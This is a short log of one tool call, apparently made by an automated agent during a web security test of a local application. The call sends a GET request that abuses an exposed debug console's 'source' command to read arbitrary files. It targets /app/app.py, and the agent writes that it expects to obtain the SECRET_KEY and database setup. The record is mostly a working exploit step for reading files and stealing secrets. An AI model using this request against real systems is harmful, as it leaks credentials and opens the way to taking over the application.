# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if cmd=source with f param reads arbitrary file we get full app.py source including SECRET_KEY and init_db","directly_call_identifier":"debugger_source_read_app_py","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/employee/login?__debugger__=yes\u0026cmd=source\u0026f=/app/app.py\u0026s=ZHIQkwDAMQ3PctxL78OH"}}
```

